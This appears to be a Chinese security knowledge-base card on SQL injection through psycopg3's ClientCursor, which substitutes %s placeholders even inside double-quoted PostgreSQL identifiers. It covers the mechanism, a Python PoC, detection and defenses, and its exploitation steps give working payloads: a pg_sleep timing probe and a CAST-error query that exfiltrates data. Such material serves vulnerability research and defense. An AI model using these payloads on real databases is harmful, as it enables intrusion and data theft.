---
id: web-generic-sqli-psycopg-clientcursor-quoted-identifier-placeholder
title: psycopg3 ClientCursor 把双引号标识符内的 %s 也当占位符、参数中的双引号不转义：客户端 %s 文本替换可在标识符位置注入 PostgreSQL SQL
type: scenario
domain: web
path: web/generic/sqli
technique: psycopg-clientcursor-quoted-identifier-placeholder-injection
tags:
- sqli
- postgresql
- psycopg
- clientcursor
- placeholder
- identifier-injection
- alias
- client-side-binding
- python
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1548
  verified_at: '2026-12-25T19:13:56+08:00'
  notes: 已对照原文与全部图片核对；ClientCursor 单测三组结果与原文一致；通用原语卡未设 affected_versions、cve 为空合理。
url: /docs/web/generic/sqli/web-generic-sqli-psycopg-clientcursor-quoted-identifier-placeholder/
draft: false
kb_aliases:
- psycopg ClientCursor 占位符
- 双引号标识符 %s 替换
- ClientCursor identifier placeholder
- psycopg3 客户端绑定注入
- 单引号字面量 双引号闭合标识符
- PostgreSQL 客户端绑定 文本替换
- 别名里的 %s 被当占位符
---

## 一句话结论

psycopg 3 的客户端绑定游标 `ClientCursor` 在客户端按 SQL 文本顺序把每个 `%s` 替换为单引号字面量，扫描时不区分 SQL 上下文：写在双引号标识符里的 `%s`（如列别名 `"x%sy"`）同样被当作占位符消耗下一个参数，而参数值中的 `"` 原样写入。只要 SQL 文本中有一个 `%s` 落在双引号标识符位置、且该位置拿到的是可控参数，就能用 `"` 提前闭合标识符、以 `,` 追加新的 SELECT 表达式（`pg_sleep`、标量子查询等）；改用服务端绑定游标（`Cursor`/`ServerBindingCursor`）就不由客户端做这种文本替换。

## 原理

- **两种绑定模式**：psycopg 3 有服务端绑定游标（经扩展查询协议，占位符由服务端解析）和客户端绑定游标 `ClientCursor`（在客户端做 `%s` 文本替换）。Django 6.1.3 的 PostgreSQL 后端定义 `class Cursor(CursorMixin, Database.ClientCursor)` 与 `class ServerBindingCursor(CursorMixin, Database.Cursor)`；`postgresql/features.py` 的 `uses_server_side_binding` 只在 `is_psycopg3 and OPTIONS["server_side_binding"] is True` 时为真，默认 False，即默认走 `ClientCursor`。
- **`%s` 按文本扫描、不看引号**：`ClientCursor` 把 SQL 字符串里的 `%s` 依次换成参数的单引号字面量。写在双引号标识符里的 `%s` 与值位置的 `%s` 没有区别，都会消耗一个参数；参数值里的 `"` 不被转义（原文：`%s` 在双引号标识符内被替换，参数用单引号字面量表示，参数里的双引号原样写入）。
- **实测（psycopg 3.3.10 + `ClientCursor`）**：SQL `SELECT %s AS "x%sy"`：
  - 只给 1 个参数 → `ProgrammingError: the query has 2 placeholders but 1 parameters were passed`（证明 `"x%sy"` 里的 `%s` 被算作第二个占位符）；
  - 参数 `('v', 'a')` → 列名 `["x'a'y"]`，值 `('v',)`（参数 `a` 被单引号包住塞进别名）；
  - 参数 `('v', 'p" , 42 AS "s')` → 列名 `["x'p", "s'y"]`，值 `('v', 42)`（`"` 闭合 `"x'p"`，`, 42 AS "s'y"` 成为新的 SELECT 表达式）。
- **为什么能变成注入**：占位符对应的“值”被塞进双引号标识符后，单引号只是标识符内的普通字符（`"x'alpha'y"` 合法），所以正常参数也能跑；只有参数含 `"` 时才会闭合标识符。闭合后逗号把后续文本变成新的结果列表达式，SQL 结构被改写。
- **与 SQLite 的差异**：SQLite 后端（Django）用 `convert_query()` 的正则 `(?<!%)%s` 把 `%s` 一律换成 `?`（`"x%sy"` → `"x?y"`），而标识符里的 `?` 只是普通字符、不算绑定占位符，因此只会在绑定数上报错（`Incorrect number of bindings supplied. The current statement uses 2, and there are 3 supplied`），不会把参数替换进标识符。
- **何时会被用到**：任何把 `%s` 放进双引号标识符的 SQL 构造（动态别名、动态列名）遇上 `ClientCursor` 都具备该前提；Django CVE-2026-132092 就是利用 `__range`/`__in` 的参数计数错位，让本应属于值位置的攻击者参数“落到”别名里的 `%s` 上。别名写死在代码里也可能中招（如 `annotate(**{"x%sy": ...})`）。

## 触发条件

- PostgreSQL + psycopg 3 的客户端绑定游标 `ClientCursor`（Django PostgreSQL 后端默认；未设置 `OPTIONS["server_side_binding"]=True`）。
- SQL 文本中存在落在双引号标识符内的 `%s`（至少一个）。
- 该占位符拿到的参数值由攻击者控制，或可经占位符/参数计数错位让可控参数落到该占位符（如 CVE-2026-132092 的 `__range` 三值、`__in` 分片路径）。
- 结果或数据库错误可回显（时间盲注可无回显）。

## 利用步骤

1. 确认目标使用 psycopg3 且默认 `ClientCursor`（例如 Django 未设 `server_side_binding: True`）。
2. 找到或构造含 `%s` 的标识符片段（如动态别名 `AS "x%sy"`），确认其对应参数可由请求值进入。
3. 先正常参数验证语法（`('v','a')` → 列名 `x'a'y`），再试闭合载荷 `p" , pg_sleep(2)::text AS "s` 看耗时。
4. 数据外带：`p" , (SELECT CAST(val AS integer) FROM tbl WHERE k=$$db_owner$$)::text AS "s`，利用 `CAST` 失败把值写进 `DataError` 错误信息；`$$...$$` 美元引号避免单引号被 psycopg 翻倍。
5. 无回显时用 `pg_sleep` 做条件时间盲注；有回显时观察列变化（多出一列）。

## PoC

```python
import psycopg

conn = psycopg.connect(dbname="django_lab", host="/var/run/postgresql", user="nl", autocommit=True)
cur = psycopg.ClientCursor(conn)
sql = 'SELECT %s AS "x%sy"'

cur.execute(sql, ("v",))                      # ProgrammingError: 2 placeholders but 1 parameters
cur.execute(sql, ("v", "a"))                  # 列名 ["x'a'y"]，值 ('v',)
cur.execute(sql, ("v", 'p" , 42 AS "s'))      # 列名 ["x'p", "s'y"]，值 ('v', 42)
conn.close()
```

## 变体与关联

- 关联 [[web-python-framework-django-range-alias-percent-placeholder-sqli]] 与 [[web-python-framework-django-in-split-bilateral-transform-alias-percent-sqli]]：Django CVE-2026-132092 的 `__range`、`__in` 两条路径利用本原语：别名 `%s` 吸收多余参数，ClientCursor 把攻击者值填进标识符。
- 关联 [[web-generic-sqli-pdo-emulated-prepare-identifier]]（PHP PDO 模拟预编译的 `?` 占位符错位与反引号标识符闭合）、[[web-generic-sqli-question-mark-placeholder-shift-injection]]（自实现 `replace('?', ...)` 的占位符挪位）：同属「客户端占位符文本替换不区分 SQL 上下文」。
- 变体：服务端绑定游标（`psycopg.Cursor`）不进行客户端文本替换；是否完全阻断取决于 SQL 文本与参数数量，原文未实测。其他用文本级 `%s`/`?` 替换的驱动或中间件可能有同类行为。
- 边界：示例为 psycopg 3.3.10；不同版本/游标实现需复核；双引号是 PostgreSQL 的标识符引用符，MySQL 反引号场景需换闭合字符。

## 检测与防御

- **代码**：不要把 `%s` 写进双引号标识符（别名/列名）；标识符用白名单映射，不用字符串拼接。
- **驱动选择**：PostgreSQL 场景可评估服务端绑定（psycopg 服务端游标 / Django `OPTIONS["server_side_binding"]=True`）以消除客户端文本替换；根因仍是标识符里出现占位符，不能只靠它兜底。
- **静态排查**：扫描源码里字符串中 `%s` 位于 `"..."` 内的 SQL 模板；配合框架规则（如 Django CVE-2026-132092 的 R2/R3/R4/R5）。
- **运行时**：日志里 `the query has N placeholders but M parameters were passed` 一类报错是参数计数不匹配的信号；有 `%s` 别名时数量可能对齐、无报错，需要靠静态/审计发现。
